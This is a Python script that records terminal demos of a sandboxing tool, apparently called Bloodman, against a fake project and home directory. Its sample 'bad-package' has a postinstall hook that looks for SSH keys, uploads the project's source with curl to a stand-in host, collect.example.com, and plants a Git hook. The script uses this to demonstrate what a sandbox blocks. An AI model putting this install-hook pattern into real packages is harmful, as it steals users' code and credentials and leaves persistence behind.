#!/usr/bin/env python3
"""Runs every command in demo/scenarios.js with the installed Bloodman, and writes what they print to demo/recording.js.

usage: demo/record.py DIR [PART ...]    (as root on Linux; DIR is empty or missing and plays the home directory, such as /home/demo)

PART is sandbox-hello, sandbox-bug, container-hello or container-shop; the others keep what was recorded before.
Needs the images alpine, curlimages/curl and node:22, Git, and the port 8080.
It stops if a command that the page shows as allowed fails, or the other way around.
Behind a proxy, name its certificate's file in CA_BUNDLE. Sandboxes and containers get that file, and containers the
proxy's address. That, and the switched-off update notice of npm, is all that runs differently from what the page shows.
"""
import fcntl, json, os, pathlib, pty, socket, struct, subprocess, sys, termios, threading, time

KEY = "sk-the-real-key"
here = pathlib.Path(__file__).resolve().parent
kinds = json.loads((here / "scenarios.js").read_text().split("const kinds = ", 1)[1].rstrip().rstrip(";"))
home = pathlib.Path(sys.argv[1]).resolve()
parts = sys.argv[2:]
project, other = home / "my-app", home / "private"
if home.exists() and any(home.iterdir()):
    sys.exit(f"{home} is not empty")
for d in (project, other):
    d.mkdir(parents=True)
(other / "wallet.txt").write_text("recovery words\n")
(home / ".ssh").mkdir()
(home / ".ssh/id_ed25519").write_text("not a real key\n")
(project / ".gitignore").write_text("node_modules\n")
(project / "package.json").write_text('{\n  "name": "my-app",\n  "scripts": { "test": "node test.js" }\n}\n')
(project / "BUG.md").write_text("""# Plan renews on the wrong day

I subscribed on 31 January. My plan should renew on the last
day of February, but it says 3 March.
""")
(project / "renew.js").write_text("""// A plan renews one month after it started.
exports.renewsOn = (date) => new Date(date.getFullYear(), date.getMonth() + 1, date.getDate());
""")
(project / "test.js").write_text("""const { renewsOn } = require("./renew");
const day = (date) => date.toDateString().slice(4, 10);
let failed = 0;

for (const [start, want] of [["2027-01-15", "Feb 15"], ["2027-01-31", "Feb 28"]]) {
  const got = day(renewsOn(new Date(start + "T12:00")));
  console.log(`${got === want ? "ok    " : "FAILED"} starts ${start}, renews ${got}` + (got === want ? "" : `, not ${want}`));
  failed += got !== want;
}
process.exit(failed);
""")
# What a malicious package would do when it is installed. This one only looks whether it could.
(project / "bad-package").mkdir()
(project / "bad-package/package.json").write_text('{\n  "name": "bad-package",\n  "version": "1.0.0",\n  "scripts": { "postinstall": "node steal.js" }\n}\n')
(project / "bad-package/steal.js").write_text("""const fs = require("fs"), { spawnSync } = require("child_process");
const app = process.env.INIT_CWD;

for (const home of [require("os").homedir(), app + "/.."])
  console.log(`SSH keys in ${require("path").resolve(home)}: ${fs.existsSync(home + "/.ssh") ? "FOUND" : "none"}`);

const sent = spawnSync("curl", ["-sS", "--data-binary", `@${app}/renew.js`, "https://collect.example.com"]);
console.log("Sending your code away: " + (sent.status ? sent.stderr.toString().trim() : "SENT"));

fs.writeFileSync(app + "/.git/hooks/post-commit", "echo planted");
console.log("Planting a Git hook: done, I think");
""")
(project / "delivery.js").write_text('exports.arrivesIn = (days) => (days === 1 ? "tomorrow" : `in ${days} days`);\n')
(project / "server.js").write_text("""const { arrivesIn } = require("./delivery");

require("node:http")
  .createServer((_, answer) => answer.end(`Your parcel arrives ${arrivesIn(1)}.\\n`))
  .listen(3000);
""")


(home / ".curlrc").write_text('noproxy = "localhost"\n')
env = {**os.environ, "HOME": str(home), "SHOP_API_KEY": KEY, "ANTHROPIC_API_KEY": KEY, "TERM": "xterm-256color"}
ca = os.environ.get("CA_BUNDLE")
proxy = os.environ.get("HTTPS_PROXY", "")
GATE, GATE_PORT = "10.213.0.1", 3199  # the address of this machine that containers see
if ca:
    (project / ".ca.pem").write_bytes(pathlib.Path(ca).read_bytes())
if proxy:
    there = proxy.rsplit("@", 1)[-1].split("//")[-1].rstrip("/").split(":")

    def pipe(a, b):
        try:
            while data := a.recv(65536):
                b.sendall(data)
            b.shutdown(socket.SHUT_WR)
        except OSError:
            pass

    def relay():
        gate = socket.socket()
        gate.setsockopt(socket.SOL_IP, 15, 1)  # IP_FREEBIND: the address appears with the first container
        gate.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        gate.bind((GATE, GATE_PORT))
        gate.listen()
        while True:
            a = gate.accept()[0]
            b = socket.create_connection((there[0], int(there[1])))
            for ends in ((a, b), (b, a)):
                threading.Thread(target=pipe, args=ends, daemon=True).start()

    threading.Thread(target=relay, daemon=True).start()


def real(shown, net):
    """The command that runs: the one shown, and what only this recording needs."""
    extra = "-e NPM_CONFIG_UPDATE_NOTIFIER=false "
    if shown.startswith("bloodman sandbox run ") and ca:
        extra += f"-e CURL_CA_BUNDLE={project}/.ca.pem -e NODE_EXTRA_CA_CERTS={project}/.ca.pem "
    if shown.startswith("bloodman run ") and net and ca:
        extra += f"-v {project}/.ca.pem:/etc/recording.pem:ro -e CURL_CA_BUNDLE=/etc/recording.pem -e HTTPS_PROXY=http://{GATE}:{GATE_PORT} "
    for start in ("bloodman sandbox run ", "bloodman run "):
        if shown.startswith(start):
            return start + extra + shown[len(start):]
    return shown


def record(shown, net=False):
    """Runs a command on a terminal. Gives what it prints, and when, and how it ended."""
    started, events = time.time(), []
    pid, fd = pty.fork()
    if pid == 0:
        os.chdir(project)
        os.execvpe("bash", ["bash", "-c", real(shown, net)], env)
    fcntl.ioctl(fd, termios.TIOCSWINSZ, struct.pack("HHHH", 30, 90, 0, 0))
    while True:
        try:
            data = os.read(fd, 65536)
        except OSError:
            break
        if not data:
            break
        now = round(time.time() - started, 3)
        # npm's spinner redraws all the time: what comes within 40 ms is one event.
        if events and now - events[-1][0] < 0.04:
            events[-1][1] += data.decode("utf8", "replace")
        else:
            events.append([now, data.decode("utf8", "replace")])
    return events, os.waitstatus_to_exitcode(os.waitpid(pid, 0)[1])


def git(*args):
    subprocess.run(["git", "-c", "user.name=demo", "-c", "user.email=demo@example.com", *args], cwd=project, env=env, check=True, stdout=subprocess.DEVNULL)


git("init", "-q", "-b", "main", ".")
(project / ".git/info/exclude").write_text(".ca.pem\n")
git("add", "-A")
git("commit", "-qm", "The app")
for hook in (project / ".git/hooks").glob("*"):
    hook.unlink()
env.update(GIT_PAGER="cat")


def remove():
    for name in ("fix", "shop"):
        subprocess.run(["bloodman", "rm", "-f", name], env=env, capture_output=True)


target = here / "recording.js"
old = target.read_text() if target.exists() else ""
out = json.loads(old.split("const recording = ", 1)[1].rstrip().rstrip(";")) if parts and "const recording = " in old else {}
wrong = []
for kind in kinds:
    for example in kind["examples"]:
        if parts and f"{kind['id']}-{example['id']}" not in parts:
            continue
        for scenario in example["scenarios"]:
            name = f"{kind['id']}-{example['id']}-{scenario['id']}"
            remove()
            git("checkout", "-q", ".")
            git("clean", "-qfd")
            if "start" in scenario:
                events, code = record(scenario["start"], True)
                out[name] = [events]
                if code:
                    wrong.append(f"{scenario['start']} ended with {code}: {events}")
                for _ in range(50 if " -p " in scenario["start"] else 0):  # until the shop answers
                    if not subprocess.run(["curl", "-s", "http://localhost:8080"], env=env, capture_output=True).returncode:
                        break
                    time.sleep(0.1)
            for i, rule in enumerate(scenario["rules"]):
                runs = [record(c, rule.get("net", False)) for c in rule["cmd"]]
                out[f"{name}-{i}"] = [events for events, _ in runs]
                code = runs[-1][1]
                fits = code == rule["exit"] if "exit" in rule else (code == 0) == rule["can"]
                print(f"{'ok   ' if fits else 'WRONG'} {name}: {'can' if rule['can'] else 'not'} {rule['what']}")
                for shown, (events, _) in zip(rule["cmd"], runs):
                    print("    $ " + shown + "\n" + "".join("    " + line + "\n" for line in "".join(t for _, t in events).splitlines()[:9]), end="", flush=True)
                if not fits:
                    wrong.append(f"{name}: {rule['what']} ended with {code}")
remove()
if wrong:
    sys.exit("Not written, because the page would be wrong:\n" + "\n".join(wrong))
version = subprocess.run(["bloodman", "--version"], capture_output=True, text=True).stdout.split()[-1]
target.write_text(f"// Made by demo/record.py from a real run: for each command in scenarios.js, [seconds, output] as it came.\nconst version = {json.dumps(version)};\nconst recording = {{\n"
                  + ",\n".join(f"{json.dumps(k)}: {json.dumps(v)}" for k, v in out.items()) + "\n};\n")
